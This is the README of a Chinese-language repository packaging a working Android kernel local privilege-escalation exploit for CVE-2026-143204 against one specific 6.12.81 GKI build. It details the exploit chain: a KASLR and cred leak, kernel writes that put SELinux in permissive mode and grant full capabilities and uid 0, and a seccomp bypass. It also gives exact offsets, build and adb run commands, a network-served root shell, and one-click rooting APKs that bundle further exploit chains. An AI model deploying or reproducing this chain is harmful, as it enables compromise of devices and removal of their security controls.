# CVE-2026-143204 Android 16 / 6.12.81 arm64 适配

本仓库是针对下面这台目标内核构建的 **CVE-2026-143204（Use-After-Rebirth，TCP
request-child OOO 队列 UAF）** Android arm64 本地提权实现，从 shell 域
（uid 2000、SELinux Enforcing）一路拿到 uid/euid 0、满 capability、
SELinux permissive 的 root shell；可选 `--late-load` 已在本机 FinaSU
（`me.yuki.fina`）上验证到 `kernelsu ... Live` 且 `su` 落在 `u:r:ksu:s0`。

| 项目 | 值 |
|---|---|
| 目标内核 | `6.12.81-android16-6-g84df9a467c3b-abogki592481371-4k` |
| 内核镜像 | 用户提供的 `boot.img`（header v4，kernel 段 42,650,112 B） |
| `boot.img` SHA-256 | `5e81014c260fa42bfcd11bfb8a6897ee3e90dd11ac1be1f10a17528965eced05` |
| `kernel.raw` SHA-256 | `a376a67e0b708e1b1f6ac109150b6eac02fc1521b6c391531538334efc7844af` |
| 架构/页大小 | arm64 / 4096 |
| KASLR | `CONFIG_RANDOMIZE_BASE=y`，VA_BITS=39，2 MiB 对齐 |
| 入口 | `adb shell` / Shizuku shell 域（uid 2000，seccomp 0） |
| 目标安全配置 | `CFI_CLANG=y`、`PANIC_ON_OOPS=y`、`UBSAN_TRAP=y`、`KASAN_HW_TAGS=y`、`SLAB_FREELIST_HARDENED=y`、`INIT_ON_ALLOC_DEFAULT_ON=y` |

## 1. 漏洞与补丁状态

修复提交 `8cc3aef0cb198049805ecc061a2cc7b79b0ae43e` 会在
`struct inet_connection_sock` 的 `icsk_pmtu_cookie` 之后加入
`u8 unhashed_state`，并在 `inet_hash()` / `__inet_hash_connect()` 中拒绝
listener 与 connected 之间的非法角色迁移。

对本目标 `boot.img` 恢复的 BTF 检查结果：

- `struct inet_connection_sock` **没有** `unhashed_state` 字段；
- `inet_connection_sock` size 0x5d0，`icsk_pmtu_cookie @0x4f4`、
  `icsk_ca_ops @0x4f8`；
- 因此该内核未合入 `8cc3aef0cb19` 的主修复，目标构建仍可利用。

验证方式见 `tools/verify_profile.py` 和 `device/g84df9a/`。

## 2. Android 适配点

公开 Ubuntu PoC 依赖 `commit_creds` 间接调用、`msg_msg` 和 x86-64 结构布局，
不能直接用于本内核：

| 差异 | 本实现 |
|---|---|
| `CONFIG_SYSVIPC` 未开启，不能再使用 `msg_msg` 回收 `skbuff_fclone_cache` | 改为 `IPV6_2292PKTOPTIONS` 申请的 512 B `ipv6_txoptions` 对象回收 |
| `CONFIG_CFI_CLANG=y`，`commit_creds` 与 `sk_buff->destructor` 的 KCFI 类型哈希不匹配 | 使用 KCFI 合法的 `sock_ofree(struct sk_buff *)`，其行为是 `atomic_sub(skb->truesize, (u32 *)(skb->sk + 0x170))`，形成任意 32 位减法写 |
| `struct sk_buff` size 0xf8（248 B），`sk_buff_fclones` size 0x1f8 | `skb2 @0xf8`、`fclone_ref @0x1f0`、`destructor @0x60`、`fclone` bit @0x7e、`truesize @0xe8`、`users @0xec` |
| Android arm64 KASLR 偏移远大于 Ubuntu PoC 的 1 GiB 上限 | 使用 VA_BITS=39 的 `[0xf8fe00000, 0x2eafa00000)` 窗口，2 MiB 对齐校验 |
| 内核启用 binder | 用 `binder_proc` 的 kmalloc-1k 回收泄漏当前进程 `cred` 指针 |
| KASAN/UBSAN/panic 配置严格 | 在第二次写完成后启用 tracefs kprobe 任意读，在每次 purge 前验证 stale OOO 节点确实被伪 sk_buff 占据 |

已核对目标镜像：`skb_release_head_state` 的 `sk_buff->destructor` KCFI
期望哈希为 `0x121b693e`，`sock_ofree` 函数入口哈希同为 `0x121b693e`；
`commit_creds` 入口哈希为 `0x1fd6e2d6`，因此不能直接当 destructor 调用。
`skb_init` 以 size 504、flags `0x110` 创建 `skbuff_fclone_cache`，与
512 B slab 几何一致。

主链不调用 `commit_creds`，不依赖模块加载或 KernelSU/管理器；可选
`--late-load` 会在拿到 root 后加载本机已安装的 FinaSU/KernelSU，采用上游
AwesomeHyper 在 6.12.58 上已成功的最小流程（不触碰
`__tracepoint_sys_exit.funcs`）。

## 3. 完整链路

1. **Stage A — KASLR 泄漏**：IPv6 listener + `TCP_DEFER_ACCEPT` + 4096 条
   classic BPF 过滤器延迟 `P` 包；另一线程 `connect(AF_UNSPEC)` 改变角色并
   建立 V/Q 连接，使被延迟的请求创建出浅拷贝 OOO RB 树的 child；child 被
   丢弃时把共享 `sk_buff` 释放，父 socket 留下悬垂 OOO 节点。辅助连接的 B
   包回收该 fclone 槽后再次 purge，B 的 page fragment 回到 buddy；128 KiB
   pipe 环（kmalloc-2k）复用该页，`MSG_PEEK` 读出
   `anon_pipe_buf_ops + slide`。
2. **Stage B — cred 泄漏**：同样的悬垂 OOO 机制配合 64 B L + 96 B B，
   让 B 所在 order-3 页被 `binder_proc`（kmalloc-1k）回收；读 `pid`、
   `cred` 和 `freeze_wait.list` 自指针校验并取得当前进程 `cred`。
3. **写 #1**：`sock_ofree` 在 `selinux_state.enforcing` 上减 1，使 SELinux
   进入 permissive（仅当 `/sys/fs/selinux/enforce` 初始为 1 时执行，避免已
   permissive 时发生借位破坏相邻字段）。
4. **写 #2**：`cred->cap_effective.lo` 设为 `0xffffffff`，获得低 32 位满
   capability，随后挂载/打开 tracefs，kprobe `capable @addr` 形成任意内核读，
   并在每次破坏性 purge 前验证伪 `sk_buff` 确实位于 stale OOO 根节点。
5. **后续写**：`cred->uid`、`cred->euid`、`cred->securebits`（默认 47 清零）、
   `cred->cap_bset.lo/hi` 全 1；不使用已知会 panic 的
   `setresuid/setresgid`。
6. **收尾**：fork 一个 hazard keeper 永久持有所有危险 socket 的副本，然后主
   进程 exec `/system/bin/sh`（或执行 `--cmd`、或监听本地 root shell 端口）。
   keeper 关闭自己的 stdio，因此命令/交互 shell 退出后主进程可以正常返回，
   同时内核中的危险描述符不会因最后一个引用关闭而触发 panic。

## 4. 构建（GitHub Actions，最新稳定工具链）

`.github/workflows/build.yml` 在 `ubuntu-latest` 上：

1. 运行 `tools/verify_profile.py`，用目标 `vmlinux.btf` 和 `ksyms.txt` 逐项
   校验所有结构偏移、符号地址、配置前提和漏洞未修复状态；
2. 运行 `build.sh`。脚本自动读取 Google Android 仓库 XML，选择 **最新稳定版
   Android NDK**（跳过 beta/rc），下载后用其自带的 clang 以 API 级别最高的
   arm64 包装器编译静态可执行文件。CI 设置 `UAR_FORCE_LATEST_NDK=1`，强制
   忽略 runner 预装的旧 NDK；
3. 打包 `uar`、profile、ksyms_raw、run 脚本、构建信息并上传 artifact。

本地手动构建（需要网络下载 NDK）等价于：

```sh
UAR_FORCE_LATEST_NDK=1 ./build.sh
```

产物：

- `build/uar`：静态链接 arm64 Android ELF；
- `build/uar_profile.json`：本目标内核 profile；
- `build/ksyms_raw.txt`：完整 kallsyms（`--late-load` 生成 live kallsyms 用）；
- `build/run_143204.sh`：adb 推送/启动辅助脚本；
- `build/build-info.txt`：NDK/clang 版本和 SHA-256。

## 5. 使用

要求目标设备内核 `uname -r` 与
`6.12.81-android16-6-g84df9a467c3b-abogki592481371-4k` 完全一致，并且从
`shell` 域（uid 2000，seccomp 0）运行。普通 app 上下文可能无法读
`/proc/slabinfo` 或挂载 tracefs。

```sh
# 推送
adb push uar /data/local/tmp/uar
adb push uar_profile.json /data/local/tmp/uar_profile.json
adb push ksyms_raw.txt /data/local/tmp/ksyms_raw.txt
adb shell chmod 755 /data/local/tmp/uar

# 先跑非破坏性预检（不触发漏洞，不启动竞态）
adb shell /data/local/tmp/uar --profile /data/local/tmp/uar_profile.json --check

# 交互式：成功后当前 adb shell 变成 root shell（离开 shell 后 keeper 仍存活）
adb shell /data/local/tmp/uar --profile /data/local/tmp/uar_profile.json

# 单条命令模式
adb shell /data/local/tmp/uar --profile /data/local/tmp/uar_profile.json \
  --cmd 'id; grep -E "^(Uid|Gid|Cap)" /proc/self/status'

# 后台 root shell 服务（默认 127.0.0.1:14444）
adb shell /data/local/tmp/uar --profile /data/local/tmp/uar_profile.json \
  --serve 14444
adb forward tcp:14444 tcp:14444
nc 127.0.0.1 14444

# 可选：加载本机 FinaSU/KernelSU（不触碰 sys_exit 热指针）
adb shell /data/local/tmp/uar --profile /data/local/tmp/uar_profile.json \
  --late-load
# 管理器自动探测顺序：SukiSU Nova/Ultra、KernelSU-Next、KernelSU 官方、
# ReSukiSU、FinaSU、YukiSU；也可用 UAR_MANAGER=<包名> 指定。
```

也可以使用 `tools/run_143204.sh {push|check|shell|late [command]|cmd '...'|serve [port]}`。

`--check` 会核对：CPU 数量、`Seccomp: 0`、SELinux enforce 可读、
`/dev/binder` 可打开、`skbuff_fclone_cache` / `kmalloc-1k` / `kmalloc-2k`
的 slab 几何、`RLIMIT_NOFILE`、`pipe-max-size`、tracefs 入口和
`/data/local/tmp` 可写性。输出 `PREFLIGHT_OK` 后再跑正式利用链。

成功时日志包含：

```text
[+] KASLR slide=...
[+] cred=...
[+] write ok: SELinux permissive
[+] write ok: cred->cap_effective.lo
[+] kread ready; pre-purge reclaim verification armed
[+] write ok: cred->uid
[+] write ok: cred->euid
[+] write ok: cred->securebits
[+] write ok: cred->cap_bset.lo/hi
ROOT_EXEC_PROBE ...
uid=0(root) ...
ROOT_OK uid=0 euid=0 ... CapBnd=0xffffffffffffffff enforce=0
```

`/data/local/tmp/root_proof` 会写入最终 `uid/euid/gid/egid/CapEff/enforce`。

`--late-load` 成功时在上述日志之后还会看到：

```text
[+] vivo hooks_defend unlocked
[+] late-load done: kernelsu Live manager=me.yuki.fina
LATE_LOAD_END live=1
kernelsu 331776 2 - Live ...
```

随后 `su -c id` 返回 `uid=0(root)`，SELinux context 为 `u:r:ksu:s0`，
`enforce=1`。

### 5.1 独立 APK：label=root（无 adb / Shizuku）

`app/` 是手机端一键版：普通 app 进程直接执行
`nativeLibraryDir/libuar.so`，由 Java 把 `uar_profile.json`、
`ksyms_raw.txt` 放进自己的 files 目录，并复制本机已安装 KSU 管理器
（含 FinaSU `me.yuki.fina`）的 `libksud.so` 到 files 目录后启动 143204。
不需要 adb，也不需要 Shizuku。

构建：

```sh
UAR_BIN=/path/to/uar ./app/build.sh
# 输出 app/root.apk（debug 签名，可直接侧载）
```

构建脚本在 arm64 宿主上通过 `qemu-x86_64-static` 调用 x86_64
build-tools 的 `aapt2`，其余步骤用 Java 17、d8、zipalign、apksigner。

APK v1.2 的界面包含：

- 自动滚到底的完整日志框（每行带“点击后 elapsed 秒”时间戳）；
- 实时耗时条与总结：`点击 -> ROOT_OK`、`点击 -> KSU Live`、
  `点击 -> 管理器启动`、`点击 -> native 结束`；
- “成功后自动打开 FinaSU（1.5s 稳定）”复选框，默认开启；
- “打开 FinaSU”和“复制日志”按钮，便于失败时提交完整日志。

app 域在 SELinux enforcing 下读不到 `/sys/fs/selinux/enforce`，所以
v1.2 在 `Seccomp != 0` 时假设干净 boot 的 enforcing=1 执行写 #1，并在
写 #2 后用 kread 直接校验 `selinux_state.enforcing == 0`。

app 域与 shell 域的关键差异：zygote 的 seccomp 过滤器会杀死
`finit_module(2)` 和 `mount(2)`。因此 native 检测到
`/proc/self/status` 的 `Seccomp != 0` 后：

1. kread 改用 `ns_capable` kprobe，触发 syscall 改为
   `prlimit64(1, RLIMIT_NOFILE, NULL, ...)`（pd 1 是 uid 0，app uid 触发
   `ns_capable`），避免调用被禁的 `finit_module`；
2. 完成第二笔写入后，通过 `init_task.tasks` 从尾部向前遍历，找到当前
   tid 的 `task_struct`，用 verifier 保护的 `sock_ofree` 写清除
   `thread_info.flags` 的 `TIF_SECCOMP`（bit 11）和
   `task->seccomp.mode`；
3. 之后切回原有 `capable + finit_module` kread 触发，ksud late-load 的
   `mount(2)` / `finit_module(2)` 全部在无 seccomp 的子进程中运行。

注意：app 域无法读取 `/proc/slabinfo`，链内自动回退到固定预排空；第一版
APK 的 app-mode seccomp 绕过尚未在真机上验证，且仍保留写 #1/#2 无
verifier 的固有风险。APK 必须运行在本机已有 FinaSU/KernelSU 安装的环境
下才有 late-load 管理器可用；成功后同样会留下 hazard keeper，重启前不要
强杀相关进程。

### 5.2 Shizuku 版 root APK（143204 / 99235 / 99490 三链可切换）

`app-shizuku/` 是参考 99235 源码包改造的 Shizuku 版：不再让
`untrusted_app` 直接执行 143204，而是通过 Shizuku 的
`IShizukuService.newProcess()` 以 shell 身份（uid 2000，seccomp 0）运行
目标内核适配链。v2.13 起界面顶部可选 **143204**、**99235** 或
**99490**，可切换并可点
管理器行选择 MGR（143204 由 native 自动解析；99235/99490 传 `MGR`）。

- package：`com.ki123e.root`（versionCode 17 / versionName 2.13，覆盖安装
  原 app 版）；label：`root`
- Shizuku 权限：`moe.shizuku.manager.permission.API_V23` +
  `rikka.shizuku.ShizukuProvider`
- **143204 链**：`uar`、`uar_profile.json`、`ksyms_raw.txt`、`run.sh`
  部署到 `/data/local/tmp/uar143204/`
- **99235 链**：`cve99235`、`exp_leak`、`kopatch`、
  `cve99235_profile.txt`、`profile.json`、`ko-syms-full.txt.gz`、`run.sh`
  部署到 `/data/local/tmp/r99235/`；带 `SETTLE=180` 开机沉降检查，
  run.sh 还要完成 ksud install、post-fs-data/services、SELinux policy
  补丁和 vr tracepoint 中和
- **99490 链**：`p3pd2505`（NagasakiUltra 目标 g84df9a fast path
  二进制）部署到 `/data/local/tmp/chain99490/`；`run.sh` 先从
  `MGR`/`/data/local/tmp/ksud_pkg` 找管理器 `ksud`，预提取
  `android16-6.12_kernelsu.ko` 到 `/data/local/tmp/ksu.ko`，再以
  `CHAIN_MERGE_S23=1 CHAIN_INPROC_RESTORE=1 CHAIN_SKIP_S4=1
  CHAIN_SESSION_S=8 CHAIN_NO_EXTRACT=1 P3_DENSE_MS=300 timeout 90`
  运行
- 日志：每次运行自动写入 app 外部目录
  `Android/data/com.ki123e.root/files/root-logs/<时间>-<chain>.log`，并在
  运行结束后通过 MediaStore 导出到
  `/sdcard/Download/DSH-Go/root-logs/`；`last-run.txt` 只保留最近一次，
  历史日志不会覆盖。
- “清空日志”按钮清空当前界面和 `last-run.txt`，历史归档保留。
- 通过 Shizuku 执行：

```sh
# 143204
cd /data/local/tmp/uar143204 && ./uar --profile uar_profile.json \
  --late-load --cmd 'id; grep "^kernelsu " /proc/modules' 2>&1
# 99235
MGR=<mgr> sh /data/local/tmp/r99235/run.sh 2>&1
# 99490
MGR=<mgr> sh /data/local/tmp/chain99490/run.sh 2>&1
```

- 界面提供 Shizuku/内核/KSU/su/管理器状态、实时日志、点击到
  ROOT_OK/KSU Live/FinaSU 管理器启动/native 结束的耗时、成功后 1.5s
  自动打开管理器、打开管理器与复制日志；99235 链会解析
  `STEP=su_ok`/`RESULT=OK` 并显示同名耗时统计

**99490 快速链说明：** v2.4 的 `chain99490-src` 全 CPU 扫描移植会出现
S1 超过 10s、子进程继续运行而父进程 park 的问题（app 等到管道关闭显示
538s）。v2.5 改用 NagasakiUltra 2.1.0 的目标 `g84df9a` fast path：

- 目标结构偏移与 BTF 一致（hid/wacom/uhid/cred）；
- 目标符号/call-site 和 kallsyms 已内嵌；
- 关键优化：`CHAIN_MERGE_S23` 合并 S2+S3、`CHAIN_INPROC_RESTORE` 在
  进程内恢复 PHLE、`CHAIN_SKIP_S4` 跳过 S4、`P3_DENSE_MS=300`；
- 在干净 boot 上复现成功：`chain root_live_at=709ms`，
  `finit rc=0`，`chain done kernelsu_live=true total=1024ms`，
  policy apply/restore 完成；
- `chain99490-src/` 的全 CPU 扫描版仍保留作为研究源码，但 v2.5 app
  实际使用的是 fast path 二进制。

### 5.4 143204 UAR204 快速链（v2.13，实验）

界面在 143204 下新增复选框 `143204 使用 UAR204 快速链（实验，优先压速度）`，
默认勾选；取消勾选就回到已验证的 `app-143204` 风格稳定链。

快速链源码/资产来自公开 UAR204 项目的 PD2505 6.12.81 适配副本：
- tracefs 泄漏 slide/cred（`prepare_creds` 调用点）；
- `sock_rmem_free` CFI 合法 destructor 的 32 位减法写；
- 写 `cred->cap_effective`、`selinux_state.enforcing`；
- 读 `hooks_defend .data`（kptr_restrict=0）后补一次
  `unlocked.lock` 清零，root payload 再写
  `/sys/kernel/bsp_security/unlocked=1`；
- ptrace 注入 root payload，由管理器 `libksud.so` 执行 `late-load`；
- `UAR_KMI=android16-6.12`、`UAR_FORCE_CPUS=7,6,5,0`；
- v2.13 修复 root payload 的重复 `close(fd)` 稳定性问题，并把
  `UAR204` 的 `cap_eff` 目标改为 `0xffffffff`（为读取
  `/sys/module/hooks_defend/sections/.data` 和
  `/sys/kernel/bsp_security/unlocked`）。

公开参考项目：
- Type010/CVE-2026-143204-vivo（UAR204 2s/PD2227 链）
- ChaYeWuu/XRING-CVE-2026-143204（P1/P2/P3，SukiSU Nova 兼容）
- xplicit-dev/RebirthRoot（sock_rfree/__sock_wfree 多写）
- xiaohainb666/cve-2026-99235-vivo6.12（截图中的 2.26s/SukiSU 路线，
  是 99235 链，不是 143204）

**验证状态：** 快速二进制 `preflight` 已在本机通过；完整 `PWN_SUCCESS` +
管理器加载还没有在干净 boot 上通过 App 复测，属于实验链。2.26s 截图
更可能是 99235/SukiSU，143204 的公开 UAR204 方案在同类设备上约 8–12s，
本机优化目标先压到最低；需要实测日志再继续调 `failsafe` 参数。

构建（需要 Shizuku API jars，已放在 `app-shizuku/libs/`）：

```sh
cd app-shizuku
./build.sh    # 默认使用 out/root-shizuku/uar 的 v2.1 优化二进制/profile
# 输出 app-shizuku/root.apk
```

前置：手机已安装并运行 Shizuku，且 `root` 已获得 Shizuku 授权。Shizuku
没启动时界面会显示“Shizuku 未授权/未运行”，需要先用 adb/无线调试启动
Shizuku；本 APK 不依赖 app 域 seccomp 绕过，因此不会重跑 app 域那条
未验证的写 #1/#2 路径。

### 5.3 速度优化（v2.11：d7c0 优先表版 + 工作版直接启动）

143204 的耗时几乎全部等于 Stage B 的重试次数；5.31s 是 KASLR/cred
首轮命中、写阶段只重试 13 次的快路径，31s 则是约 31 次重试的常态。
v2.1 做了三类优化：

1. **Stage B timing 优先级表**：从 5.31s 日志与两次约 31s 日志统计，
   `(delay,lead,qlag)` 配置 `(28,0,2000)` 出现 3/3 次成功，
   `(16,30000,0)`、`(32,10000,2000)`、`(18,30000,0)` 各 2/3，
   `(28,30000,0)`、`(32,30000,0)`、`(24,10000,0)` 各 2/2。
   现在每次写先从这组配置开始，再走原有 66 个配置的 cycle。
   v2.7 又加入上次成功的 timing 配置作为下一写的首选，并把日志中
   实测成功的 `(32,0,2000)`、`(24,30000,0)`、`(18,10000,0)` 提到
   优先表（共 10 个），减少盲试。
2. **CapEff 后提高优先级**：写完 `cap_effective.lo` 后调用
   `setpriority(PRIO_PROCESS,0,-20)`，让后续 timing 敏感的写尽量不被
   后台进程抢占；新创建的 race 线程继承 nice。
3. **UI/日志批处理**：Shizuku 版每次写日志改为 150ms 批量刷新，计时器
   250ms，减少竞态期间的 UI 渲染与 IPC 抖动。

另外增加 KASLR/cred leak 成功时的 `i/delay/lead/qlag/vlag` 日志，
下一轮可直接把成功配置前移。

**v2.11 修复说明：** 用户给出的另一个 App（`app-143204` 启动器）真机日志
显示 `SB timing order: 10 preferred then legacy cycle`，并用 38.88s 成功
到 `ROOT_ON/LATE_LOAD_END live=1`，证明 `d7c0ca70…` 优化二进制本身可用。
问题在 v2.7 的 App 启动包装：额外传了 `UAR_MANAGER` 且通过 `run.sh`
启动，和已经验证的 `app-143204` 不一致。v2.11 改为：

- `uar` = `d7c0ca70…`（10 项优先表 + 上次成功 timing 复用）
- profile = `fb3104a9…`（该二进制要求 task/app-mode 字段，缺
  `sym_init_task` 会直接 profile load failed）
- 直接 `cd /data/local/tmp/uar143204 && ./uar --profile uar_profile.json
  --late-load --cmd 'id; grep "^kernelsu " /proc/modules'`
- 不传 `UAR_MANAGER`，让 native 自动解析管理器
- 部署后 `sync`

早期 v2.8 曾临时回退到工作版 `b7778405…` + `ca20ec73…` profile；
v2.11 已用上述已验证启动方式恢复优化版。

## 6. 重要限制与现场注意

- **必须重启清理**：发生成功 race 后，被保留的 socket 与 stale OOO 状态只能
  通过重启安全清除。hazard keeper 必须保持存活；手动 `kill -9` keeper 或
  关闭最后一个危险 fd 可能触发内核 panic。
- 通用 GKI 构建上的堆布局、RCU 时序、CPU 数量与内存压力会影响竞态命中率；
  链内已使用与 6.12.58 实机验证版相同的 timing pool、guard 池和 pre-purge
  verifier。
- profile 的 `verified` 字段为 1：2026-12-20 已在目标
  `6.12.81-android16-6-g84df9a467c3b-abogki592481371-4k` 真机上验证
  root-shell 链与最小 FinaSU late-load 链。证据见
  [2026-12-20-fina-lateload-success.txt](evidence/2026-12-20-fina-lateload-success.txt)。
- 运行过程中若在写 #1/#2（尚无 kprobe verifier）出现 reclaim miss，可能
  panic；写 #3 起 verifier 会安全放弃 miss 并重试。
- **late-load 与 64 位热指针。** 2026-12-20 的真机日志显示，核心链已经成功
  完成 KASLR 泄漏、cred 泄漏、SELinux permissive、`cap_effective` 写入和
  `ROOT_OK`。随后那一版 `--late-load` 试图把
  `__tracepoint_sys_exit.funcs`（64 位热指针）拆成两次 32 位减法清零，
  清低 32 位后指针短暂变成 `0xffffffXX00000000`，每个 syscall exit 都会
  解引用它并 panic。99235 的 app 路线要求用**原子 8 字节写**
  （`CVE99235_MODE=w8`）处理该指针。
- 但上游 AwesomeHyper 在 6.12.58 / `me.yuki.fina` 的成功 FinaSU late-load
  记录**没有清 `__tracepoint_sys_exit.funcs`，也未观察到 watchdog 击杀**
  （`notes/2026-12-17-lateload-chain.md`）。本版 143204 的 `--late-load`
  因此采用同样的最小流程：解锁 `hooks_defend` 的 `unlocked` 一次性锁 →
  live kallsyms + 私有 mount ns → `libksud.so late-load --allow-shell
  --package-name <pkg>` → `kernelsu Live` 即成功；**不再写
  `__tracepoint_sys_exit.funcs`**。需要追加 `ksud install` /
  `post-fs-data` / `services` 和 SELinux 策略修补时，设置
  `UAR_LATE_POST_INIT=1`（默认关闭，先验证模块能否加载）。

## 7. 文件说明

| 路径 | 说明 |
|---|---|
| `src/uar.c` | Stage A/B、写原语、root 收尾 |
| `src/stageb.inc` | 512 B txoptions 回收、guard 池、binder cred 泄漏 |
| `src/kread.inc` | tracefs kprobe 任意读、pre-purge 校验 |
| `src/lateload.inc` | 最小 FinaSU/KernelSU late-load、管理器探测、hooks_defend unlocked 解锁 |
| `src/appmode.inc` | app 域 `init_task` 任务遍历、TIF_SECCOMP/seccomp.mode 清除 |
| `src/profile.c/.h` | 运行时 JSON profile 加载与 `uname -r` 校验 |
| `app/` | 独立 `root` APK 源码与构建脚本 |
| `profiles/g84df9a-6.12.81-cve143204-profile.json` | 本目标 profile |
| `device/g84df9a/` | 目标内核配置、BTF、kallsyms、boot 元数据 |
| `tools/verify_profile.py` | profile ↔ BTF/符号静态校验 |
| `tools/run_143204.sh` | adb 部署/启动辅助 |

## 8. 来源与许可

GPL-2.0-only。Android 6.12 移植骨架派生自 Yunnijian 的公开项目
`AwesomeHyper/CVE-2026-143204`（GPL-2.0-only），并基于 Hyunwoo Kim
（@v4bel）公开的 Use-After-Rebirth 研究与 Ubuntu PoC。详见 `NOTICE`。
